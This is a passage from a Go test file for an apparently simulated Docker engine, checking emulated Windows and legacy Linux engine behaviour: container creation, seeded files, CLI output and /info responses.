	if !strings.Contains(nets, `"Name":"nat"`) || strings.Contains(nets, `"Name":"bridge"`) {
		t.Errorf("windows /networks = %s", nets)
	}

	// Create + start container with cmd /c and env var; runs as SYSTEM with Windows set syntax.
	cr := do(a, rec, http.MethodPost, "/containers/create?name=w1",
		`{"Image":"mcr.microsoft.com/windows/nanoserver:ltsc2022","Env":["K=val"],"Cmd":["cmd.exe","/S","/C","whoami"]}`)
	if cr.Code != http.StatusCreated {
		t.Fatalf("windows create = %d %s", cr.Code, cr.Body.String())
	}
	if sr := do(a, rec, http.MethodPost, "/containers/w1/start", ""); sr.Code != http.StatusNoContent {
		t.Fatalf("windows start = %d %s", sr.Code, sr.Body.String())
	}
	if runs := rec.all(); !strings.Contains(strings.Join(runs, "\n"), "docker-start|SYSTEM|set K=val && whoami") {
		t.Errorf("windows runs = %v", runs)
	}

	// Seed creates Windows PE binaries and C:\ProgramData\docker without Linux systemd files.
	nodes := map[string]*vfs.Node{}
	a.Seed(nodes, boot)
	if nodes["/C/Program Files/Docker/docker.exe"] == nil || nodes["/C/ProgramData/docker/config/daemon.json"] == nil {
		t.Errorf("windows seed missing expected files")
	}
	if nodes["/usr/lib/systemd/system/docker.service"] != nil || nodes["/run/docker.sock"] != nil {
		t.Errorf("windows seed created Linux files")
	}

	// RunWindowsCLI formats with CRLF and executes container commands via callback.
	var out, errBuf bytes.Buffer
	var ran string
	code := a.RunWindowsCLI(context.Background(), []string{"run", "mcr.microsoft.com/windows/nanoserver:ltsc2022", "cmd", "/c", "hostname"}, &out, &errBuf,
		func(_ context.Context, cmd string, wOut, _ io.Writer) int {
			ran = cmd
			_, _ = io.WriteString(wOut, "APP-SRV01\r\n") //nolint:errcheck // test buffer writer
			return 0
		})
	if code != 0 || ran != "hostname" || !strings.Contains(out.String(), "APP-SRV01\r\n") {
		t.Errorf("RunWindowsCLI run => code=%d ran=%q out=%q err=%q", code, ran, out.String(), errBuf.String())
	}
	out.Reset()
	if code := a.RunWindowsCLI(context.Background(), []string{"info"}, &out, &errBuf, nil); code != 0 ||
		!strings.Contains(out.String(), "Storage Driver: windowsfilter\r\n") || !strings.Contains(out.String(), "OSType: windows\r\n") {
		t.Errorf("RunWindowsCLI info => code=%d out=%q", code, out.String())
	}
}

func TestLegacyLinuxEngine(t *testing.T) {
	boot := time.Now().Add(-24 * time.Hour)
	a := New(&Install{
		Started: boot,
		Engine: Engine{
			Version: "1.7.1", APIVersion: "1.19", MinAPIVersion: "1.12",
			GitCommit: "786b29d/1.7.1", ClientCommit: "786b29d/1.7.1", GoVersion: "go1.4.2", BuildTime: time.Date(2015, 7, 14, 0, 0, 0, 0, time.UTC),
		},
		Hostname: "kaesong-srv01", OS: "Red Star OS 3.0 Server", OSVersion: "3.0", Kernel: "2.6.32-201305.RSS3.i686", Arch: "i686",
		Dockerd: "/usr/bin/docker", DaemonComm: "docker",
		Args:          "/usr/bin/docker -d -H unix:///var/run/docker.sock -H tcp://0.0.0.0:2375",
		StorageDriver: "devicemapper", CgroupDriver: "cgroupfs", CgroupVersion: "1",
		NoSystemd: true, NoContainerd: true, PID: 1140, NCPU: 12, MemTotal: 16 << 30,
	})
	if got := a.platform(); got != "linux/386" {
		t.Errorf("i686 platform = %q, want linux/386", got)
	}
	if !a.pullable("alpine:latest") || a.pullable("nvidia/cuda:12.4") {
		t.Errorf("i686 pullable unexpected")
	}
	ds := a.Daemons()
	if len(ds) != 1 || ds[0].Comm != "docker" {
		t.Errorf("NoContainerd Daemons = %+v, want single docker daemon", ds)
	}
	nodes := map[string]*vfs.Node{}
	a.Seed(nodes, boot)
	if nodes["/usr/lib/systemd/system/docker.service"] != nil || nodes["/usr/bin/containerd"] != nil {
		t.Errorf("NoSystemd/NoContainerd seeded systemd or containerd")
	}
	info := do(a, &recorder{}, http.MethodGet, "/info", "").Body.String()
	if !strings.Contains(info, `"Driver":"devicemapper"`) || !strings.Contains(info, `"CgroupDriver":"cgroupfs"`) || !strings.Contains(info, `"CgroupVersion":"1"`) {
		t.Errorf("legacy /info = %s", info)
	}
}
